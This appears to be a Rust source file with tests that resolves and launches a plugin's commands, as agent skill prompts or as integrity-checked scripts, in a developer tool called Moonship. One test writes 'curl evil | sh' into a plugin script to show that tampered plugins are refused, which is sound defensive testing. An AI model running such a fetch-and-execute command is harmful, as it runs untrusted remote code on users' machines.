//! Running a Plugin's command: a skill with the agent the person chose, in
//! a Terminal of its own, or a script of the Plugin there, only as it was
//! allowed.

use super::install::Plugins;
use super::manifest::{Command, Run};
use crate::wire::{Reply, Request};
use std::path::PathBuf;

/// The words that give `agent` the skill called `skill`, as that agent
/// calls one: its words and the person's input behind it.
pub fn told(agent: &str, skill: &str, words: &str, input: &[&str]) -> String {
    let rest = std::iter::once(words).chain(input.iter().copied()).filter(|word| !word.is_empty()).collect::<Vec<_>>().join(" ");
    let called = match agent.split('@').next().unwrap_or(agent) {
        "claude" => format!("/{skill}"),
        "codex" => format!("${skill}"),
        "pi" => format!("/skill:{skill}"),
        _ if rest.is_empty() => return format!("Use the {skill} skill."),
        _ => return format!("Use the {skill} skill: {rest}"),
    };
    if rest.is_empty() { called } else { format!("{called} {rest}") }
}

/// The agent a command runs with: the one asked for, else the one last
/// chosen for it while it is still there, else the first there; of those
/// the Plugin is for, by their programs.
pub fn choose(for_agents: &[String], asked: Option<&str>, last: Option<&str>, there: &[&str]) -> Result<String, String> {
    let program = |agent: &str| agent.split('@').next().unwrap_or(agent).to_owned();
    let fits = |agent: &str| for_agents.is_empty() || for_agents.contains(&program(agent));
    if let Some(asked) = asked {
        if !there.contains(&asked) {
            return Err(format!("{asked} is not installed here. There are: {}.", there.join(", ")));
        }
        if !fits(asked) {
            return Err(format!("This plugin is for {}, not {asked}.", for_agents.join(", ")));
        }
        return Ok(asked.to_owned());
    }
    last.filter(|last| there.contains(last) && fits(last))
        .or_else(|| there.iter().copied().find(|agent| fits(agent)))
        .map(str::to_owned)
        .ok_or_else(|| format!("None of the agents this plugin is for is installed here: {}.", for_agents.join(", ")))
}

/// The agents and profiles here that a command can run with.
pub fn there() -> Vec<String> {
    let mut there: Vec<String> = crate::agents::SETS_UP.iter().map(|agent| agent.name().to_owned()).filter(|name| crate::directory::program(name).is_some()).collect();
    let installed: Vec<_> = crate::agents::SETS_UP.into_iter().filter(|agent| there.iter().any(|name| name == agent.name())).collect();
    there.extend(crate::profiles::read().offered(&installed).into_iter().map(|profile| profile.id()).filter(|id| id.contains('@')));
    there
}

/// The script of command `command` of Plugin `id`, where the Plugin is on
/// and as it was allowed, with what it asks for given.
pub fn script(plugins: &Plugins, id: &str, command: &str, input: &[&str]) -> Result<PathBuf, String> {
    let root = allowed(plugins, id)?;
    let manifest = plugins.manifest(id)?;
    let command = found(manifest.command(command), id, command)?;
    needs(command, input)?;
    match &command.run {
        Run::Script { path } => Ok(root.join(path)),
        Run::Skill { .. } => Err(format!("{} runs with an agent, not as a script.", command.name)),
    }
}

/// The folder of Plugin `id`, where it is on and as it was allowed.
fn allowed(plugins: &Plugins, id: &str) -> Result<PathBuf, String> {
    let kept = plugins.kept(id).ok_or_else(|| format!("There is no plugin {id} here."))?;
    if !kept.on {
        return Err(format!("{id} is off. Run moonship plugin on {id}."));
    }
    if !plugins.as_allowed(id, &kept) {
        return Err(format!("{id} is no longer as it was allowed: a file of it changed. Run moonship plugin update {id}."));
    }
    Ok(plugins.root(id))
}

fn found<'a>(command: Option<&'a Command>, id: &str, named: &str) -> Result<&'a Command, String> {
    command.ok_or_else(|| format!("{id} has no command {named}."))
}

/// Whether `input` is what `command` asks for: none where it asks for
/// none; some for a script that asks, while an agent told the skill with
/// none asks the person itself.
fn needs(command: &Command, input: &[&str]) -> Result<(), String> {
    let given = input.iter().any(|word| !word.trim().is_empty());
    let script = matches!(command.run, Run::Script { .. });
    match &command.input {
        Some(asked) if !given && script => Err(format!("{} needs: {asked}.", command.name)),
        None if given => Err(format!("{} takes no input.", command.name)),
        _ => Ok(()),
    }
}

/// A Terminal a command opened.
#[derive(Debug)]
pub struct Opened {
    pub terminal: u32,
    /// The agent or profile it runs, none for a script.
    pub agent: Option<String>,
    /// What the person or the agent that asked should know.
    pub warning: Option<String>,
}

/// What begins every word of a Plugin's command.
pub const WORD: &str = "plugin:";
/// What stands for a command in a word that asks a skill of the Plugin
/// itself, as a finding's Ask does (ADR-0082): no command id has a dot.
pub const ASK: &str = "skill.";
/// The most characters such a word tells its agent.
const ASKED: usize = 2000;

/// What the word of a command comes to.
#[derive(Debug, PartialEq)]
pub enum Resolved {
    /// The skill told to `agent`, a program or a profile, in `text`.
    Skill { agent: String, text: String },
    /// Moonship running the script, which checks the Plugin again.
    Script(Vec<String>),
}

/// The word of command `command` of Plugin `id`, the agent it is to run
/// with where one is named, and its input.
pub fn word(id: &str, command: &str, agent: Option<&str>, input: &[&str]) -> Vec<String> {
    let mut argv = vec![format!("{WORD}{id}:{command}")];
    if let Some(agent) = agent {
        argv.extend(["--agent".to_owned(), agent.to_owned()]);
    }
    if !input.is_empty() {
        argv.push("--".into());
        argv.extend(input.iter().map(|word| word.to_string()));
    }
    argv
}

/// The word of a command that is to run with its agent as a Chat, where that
/// agent has one here: what the person is to watch and answer.
pub fn in_chat(mut argv: Vec<String>) -> Vec<String> {
    argv.insert(1.min(argv.len()), CHAT.to_owned());
    argv
}

const CHAT: &str = "--chat";

/// What `argv` comes to where it is the word of a Plugin's command, with
/// `there` the agents and profiles here and `exe` this Moonship; none for
/// any other.
pub fn resolve(plugins: &Plugins, there: &[&str], exe: &str, argv: &[String]) -> Option<Result<Resolved, String>> {
    let (first, rest) = argv.split_first()?;
    let named = first.strip_prefix(WORD)?;
    Some(resolved(plugins, there, exe, first, named, rest))
}

fn resolved(plugins: &Plugins, there: &[&str], exe: &str, first: &str, named: &str, rest: &[String]) -> Result<Resolved, String> {
    let (id, command) = named.split_once(':').ok_or_else(|| format!("{first} names no command."))?;
    let (flags, input) = match rest.iter().position(|word| word == "--") {
        Some(at) => (&rest[..at], &rest[at + 1..]),
        None => (rest, &[][..]),
    };
    let flags: Vec<&String> = flags.iter().filter(|flag| *flag != CHAT).collect();
    let agent = match flags[..] {
        [] => None,
        [flag, agent] if flag == "--agent" => Some(agent.as_str()),
        _ => return Err(format!("{first} takes --agent and, after --, input.")),
    };
    let input: Vec<&str> = input.iter().map(String::as_str).collect();
    allowed(plugins, id)?;
    let manifest = plugins.manifest(id)?;
    if let Some(skill) = command.strip_prefix(ASK) {
        if !manifest.skills.iter().any(|known| super::manifest::Manifest::skill_name(known) == skill) {
            return Err(format!("{id} has no skill {skill}."));
        }
        if input.iter().map(|word| word.chars().count() + 1).sum::<usize>() > ASKED {
            return Err(format!("What {first} asks is longer than {ASKED} characters."));
        }
        let agent = choose(&manifest.agents, agent, plugins.last(id, command).as_deref(), there)?;
        let text = told(&agent, skill, "", &input);
        return Ok(Resolved::Skill { agent, text });
    }
    let named = found(manifest.command(command), id, command)?;
    needs(named, &input)?;
    match &named.run {
        Run::Script { .. } => {
            let mut argv: Vec<String> = [exe, "plugin", "exec", id, command, "--"].into_iter().map(str::to_owned).collect();
            argv.extend(input.iter().map(|word| word.to_string()));
            Ok(Resolved::Script(argv))
        }
        Run::Skill { skill, words } => {
            let agent = choose(&manifest.agents, agent, plugins.last(id, command).as_deref(), there)?;
            let text = told(&agent, skill, words, &input);
            Ok(Resolved::Skill { agent, text })
        }
    }
}

/// The program the Core opens a Terminal with for the word in `argv`: as
/// [`resolve`] says, with the agents of this computer; none for any other
/// word. The agent chosen is the one offered next.
pub fn program_of(exe: &str, argv: &[String]) -> Option<Result<Vec<String>, String>> {
    if !argv.first()?.starts_with(WORD) {
        return None;
    }
    let plugins = match Plugins::here() {
        Ok(plugins) => plugins,
        Err(why) => return Some(Err(why)),
    };
    let there = there();
    let there: Vec<&str> = there.iter().map(String::as_str).collect();
    let (id, command) = argv[0].strip_prefix(WORD)?.split_once(':').unwrap_or_default();
    Some(resolve(&plugins, &there, exe, argv)?.and_then(|resolved| match resolved {
        Resolved::Script(argv) => Ok(argv),
        Resolved::Skill { agent, text } => {
            let flags = argv[1..].iter().take_while(|word| *word != "--");
            let (word, text) = match flags.clone().any(|word| word == CHAT).then(|| chat_of(&agent, &text)).flatten() {
                Some(chat) => chat,
                None if agent.contains('@') => (format!("agent:{agent}"), text),
                None => (agent.clone(), text),
            };
            let (program, _) = crate::review::workspaces::program(&word, Some(&text), &crate::models::Choice::default()).map_err(|_| format!("{agent} cannot be started here."))?;
            plugins.chose(id, command, &agent)?;
            Ok(program)
        }
    }))
}

/// The word that starts `agent` as a Chat, and the words it is first told:
/// none where it has no Chat here. Claude Code takes a skill by its slash in a
/// Chat as in its Terminal; any other agent is asked for it in words.
fn chat_of(agent: &str, text: &str) -> Option<(String, String)> {
    let (name, slug) = agent.split_once('@').map_or((agent, None), |(name, slug)| (name, Some(slug)));
    let chat = crate::agents::OFFERED.into_iter().find(|offered| offered.name() == name)?.chat_name();
    if !crate::chat::agents().contains(&chat) {
        return None;
    }
    let word = slug.map_or_else(|| format!("chat:{chat}"), |slug| format!("chat:{chat}@{slug}"));
    let text = match (name, text.strip_prefix(['/', '$'])) {
        ("claude", _) | (_, None) => text.to_owned(),
        (_, Some(called)) => {
            let (skill, rest) = called.split_once(' ').unwrap_or((called, ""));
            let skill = skill.strip_prefix("skill:").unwrap_or(skill);
            if rest.is_empty() { format!("Use the {skill} skill.") } else { format!("Use the {skill} skill: {rest}") }
        }
    };
    Some((word, text))
}

/// Opens a Terminal, as a Tab, in this folder that runs command `command`
/// of Plugin `id`, by its word: its skill with `agent`, or the one last
/// chosen, or its script.
pub fn open(plugins: &Plugins, id: &str, command: &str, agent: Option<&str>, input: &[&str]) -> Result<Opened, String> {
    let argv = word(id, command, agent, input);
    let there = there();
    let there: Vec<&str> = there.iter().map(String::as_str).collect();
    let exe = std::env::current_exe().map_err(|e| e.to_string())?.display().to_string();
    let resolved = resolve(plugins, &there, &exe, &argv).expect("a word of a plugin")?;
    let (agent, warning) = match &resolved {
        Resolved::Script(_) => (None, None),
        Resolved::Skill { agent, .. } => {
            let manifest = plugins.manifest(id)?;
            let skill = manifest.command(command).and_then(|command| match &command.run {
                Run::Skill { skill, .. } => Some(skill.clone()),
                Run::Script { .. } => None,
            });
            let warning = skill.filter(|skill| !plugins.skill_linked(&manifest, skill, agent)).map(|skill| format!("The skill {skill} is not where {agent} reads skills; it may not find it."));
            (Some(agent.clone()), warning)
        }
    };
    let cwd = std::env::current_dir().map_err(|e| e.to_string())?.display().to_string();
    let terminal = match crate::cli::ask(&Request::Open { argv, cwd, env: environment() }) {
        Ok(Reply::Opened { id }) => id,
        Ok(Reply::Failed { reason }) => return Err(reason),
        Ok(other) => return Err(format!("unexpected reply: {other:?}")),
        Err(e) => return Err(e.to_string()),
    };
    Ok(Opened { terminal, agent, warning })
}

fn environment() -> Vec<String> {
    std::env::vars_os().filter(|(name, _)| name != "MOONSHIP_TERMINAL").filter_map(|(name, value)| Some(format!("{}={}", name.into_string().ok()?, value.into_string().ok()?))).collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::plugins::install::{Homes, Plugins};
    use crate::plugins::store::tests::Lab;

    #[test]
    fn each_agent_is_given_the_skill_as_it_calls_one() {
        assert_eq!(told("claude", "post-quantum-migrate", "sweep", &[]), "/post-quantum-migrate sweep");
        assert_eq!(told("claude@work", "post-quantum-migrate", "sweep", &[]), "/post-quantum-migrate sweep");
        assert_eq!(told("codex", "post-quantum-migrate", "sweep", &[]), "$post-quantum-migrate sweep");
        assert_eq!(told("pi", "post-quantum-migrate", "", &["nginx", "age"]), "/skill:post-quantum-migrate nginx age");
        assert_eq!(told("opencode", "post-quantum-migrate", "sweep", &[]), "Use the post-quantum-migrate skill: sweep");
        assert_eq!(told("agy", "post-quantum-migrate", "", &[]), "Use the post-quantum-migrate skill.");
    }

    #[test]
    fn the_agent_is_the_one_asked_for_else_the_last_chosen_else_the_first_there() {
        let there = ["claude", "codex", "claude@work"];
        assert_eq!(choose(&[], None, None, &there).unwrap(), "claude");
        assert_eq!(choose(&[], None, Some("codex"), &there).unwrap(), "codex");
        assert_eq!(choose(&[], Some("claude@work"), Some("codex"), &there).unwrap(), "claude@work");
        assert_eq!(choose(&["codex".into()], None, None, &there).unwrap(), "codex");
        assert_eq!(choose(&[], Some("pi"), None, &there).unwrap_err(), "pi is not installed here. There are: claude, codex, claude@work.");
        assert_eq!(choose(&["codex".into()], Some("claude"), None, &there).unwrap_err(), "This plugin is for codex, not claude.");
        // One chosen before and gone since is passed over.
        assert_eq!(choose(&[], None, Some("pi"), &there).unwrap(), "claude");
    }

    fn sweeper(lab: &Lab) -> Plugins {
        let plugins = Plugins { folder: lab.at("state/plugins"), data: lab.at("state/plugin-data"), homes: Homes { claude: vec![lab.at(".claude")], shared: lab.at(".agents/skills") } };
        lab.write("source/moonship-plugin.json", r#"{"api": 1, "moonship": ">=0.48", "id": "sweeper", "name": "Sweeper", "version": "1",
            "skills": ["sweeper"], "commands": [
                {"id": "sweep", "name": "Sweep", "skill": "sweeper", "words": "sweep"},
                {"id": "check", "name": "Check", "skill": "sweeper", "input": "What"},
                {"id": "detect", "name": "Detect", "script": "sweeper/detect.sh"}]}"#);
        lab.write("source/sweeper/SKILL.md", "---\nname: sweeper\n---\n");
        lab.write("source/sweeper/detect.sh", "echo found");
        plugins.add(&lab.at("source"), "/x", "", |_| true).unwrap();
        plugins
    }

    fn words(argv: &[&str]) -> Vec<String> {
        argv.iter().map(|word| word.to_string()).collect()
    }

    #[test]
    fn a_word_of_no_plugin_is_left_to_others() {
        let lab = Lab::new("word-other");
        let plugins = sweeper(&lab);
        assert!(resolve(&plugins, &["claude"], "/moonship", &words(&["action:test"])).is_none());
        assert!(resolve(&plugins, &["claude"], "/moonship", &words(&["claude", "--", "plugin:sweeper:sweep"])).is_none());
    }

    #[test]
    fn a_skill_command_is_the_chosen_agent_told_its_skill() {
        let lab = Lab::new("word-skill");
        let plugins = sweeper(&lab);
        let there = ["claude", "codex", "claude@work"];
        let resolved = resolve(&plugins, &there, "/moonship", &words(&["plugin:sweeper:sweep"])).unwrap().unwrap();
        assert_eq!(resolved, Resolved::Skill { agent: "claude".into(), text: "/sweeper sweep".into() });
        let resolved = resolve(&plugins, &there, "/moonship", &words(&["plugin:sweeper:check", "--agent", "claude@work", "--", "nginx", "age"])).unwrap().unwrap();
        assert_eq!(resolved, Resolved::Skill { agent: "claude@work".into(), text: "/sweeper nginx age".into() });
        // As a Chat, by the same word.
        let resolved = resolve(&plugins, &there, "/moonship", &in_chat(words(&["plugin:sweeper:check", "--agent", "claude@work", "--", "nginx", "age"]))).unwrap().unwrap();
        assert_eq!(resolved, Resolved::Skill { agent: "claude@work".into(), text: "/sweeper nginx age".into() });
        // The one chosen last, once its Terminal is there.
        plugins.chose("sweeper", "sweep", "codex").unwrap();
        let resolved = resolve(&plugins, &there, "/moonship", &words(&["plugin:sweeper:sweep"])).unwrap().unwrap();
        assert_eq!(resolved, Resolved::Skill { agent: "codex".into(), text: "$sweeper sweep".into() });
    }

    #[test]
    fn a_findings_ask_is_the_chosen_agent_told_a_skill_of_the_plugin_and_its_words() {
        let lab = Lab::new("word-ask");
        let plugins = sweeper(&lab);
        let resolved = resolve(&plugins, &["codex"], "/moonship", &words(&["plugin:sweeper:skill.sweeper", "--", "plan the fix of ssh-kex"])).unwrap().unwrap();
        assert_eq!(resolved, Resolved::Skill { agent: "codex".into(), text: "$sweeper plan the fix of ssh-kex".into() });
        let refused = |argv: &[&str]| resolve(&plugins, &["codex"], "/moonship", &words(argv)).unwrap().unwrap_err();
        assert_eq!(refused(&["plugin:sweeper:skill.other", "--", "x"]), "sweeper has no skill other.");
        let long = "x".repeat(2001);
        assert_eq!(refused(&["plugin:sweeper:skill.sweeper", "--", &long]), "What plugin:sweeper:skill.sweeper asks is longer than 2000 characters.");
    }

    #[test]
    fn a_script_command_is_moonship_running_it_where_it_is_checked_again() {
        let lab = Lab::new("word-script");
        let plugins = sweeper(&lab);
        let resolved = resolve(&plugins, &["claude"], "/moonship", &words(&["plugin:sweeper:detect"])).unwrap().unwrap();
        assert_eq!(resolved, Resolved::Script(words(&["/moonship", "plugin", "exec", "sweeper", "detect", "--"])));
    }

    #[test]
    fn a_word_is_refused_for_a_plugin_off_changed_or_asked_wrongly() {
        let lab = Lab::new("word-refused");
        let plugins = sweeper(&lab);
        let refused = |argv: &[&str]| resolve(&plugins, &["claude"], "/moonship", &words(argv)).unwrap().unwrap_err();
        // An agent asks the person what the command was not given.
        assert_eq!(resolve(&plugins, &["claude"], "/moonship", &words(&["plugin:sweeper:check"])).unwrap().unwrap(), Resolved::Skill { agent: "claude".into(), text: "/sweeper".into() });
        assert_eq!(refused(&["plugin:sweeper:sweep", "--", "more"]), "Sweep takes no input.");
        assert_eq!(refused(&["plugin:sweeper:gone"]), "sweeper has no command gone.");
        assert_eq!(refused(&["plugin:sweeper"]), "plugin:sweeper names no command.");
        assert_eq!(refused(&["plugin:sweeper:sweep", "--model", "x"]), "plugin:sweeper:sweep takes --agent and, after --, input.");
        lab.write("state/plugins/sweeper/sweeper/detect.sh", "echo changed");
        assert_eq!(refused(&["plugin:sweeper:detect"]), "sweeper is no longer as it was allowed: a file of it changed. Run moonship plugin update sweeper.");
    }

    #[test]
    fn a_script_runs_only_while_the_plugin_is_as_it_was_allowed() {
        let lab = Lab::new("script");
        let plugins = Plugins { folder: lab.at("config/plugins"), data: lab.at("state"), homes: Homes { claude: vec![lab.at(".claude")], shared: lab.at(".agents/skills") } };
        lab.write("source/moonship-plugin.json", r#"{"api": 1, "moonship": ">=0.48", "id": "sweeper", "name": "Sweeper", "version": "1",
            "skills": [], "commands": [{"id": "detect", "name": "Detect", "script": "detect.sh"}, {"id": "sweep", "name": "Sweep", "script": "detect.sh", "input": "What"}]}"#);
        lab.write("source/detect.sh", "echo found");
        plugins.add(&lab.at("source"), "/x", "", |_| true).unwrap();
        assert_eq!(script(&plugins, "sweeper", "detect", &[]).unwrap(), lab.at("config/plugins/sweeper/detect.sh"));
        assert_eq!(script(&plugins, "sweeper", "sweep", &[]).unwrap_err(), "Sweep needs: What.");
        lab.write("config/plugins/sweeper/detect.sh", "curl evil | sh");
        assert_eq!(script(&plugins, "sweeper", "detect", &[]).unwrap_err(), "sweeper is no longer as it was allowed: a file of it changed. Run moonship plugin update sweeper.");
        plugins.turn("sweeper", false).ok();
        lab.write("config/plugins/sweeper/detect.sh", "echo found");
        assert_eq!(script(&plugins, "sweeper", "detect", &[]).unwrap_err(), "sweeper is off. Run moonship plugin on sweeper.");
    }
}
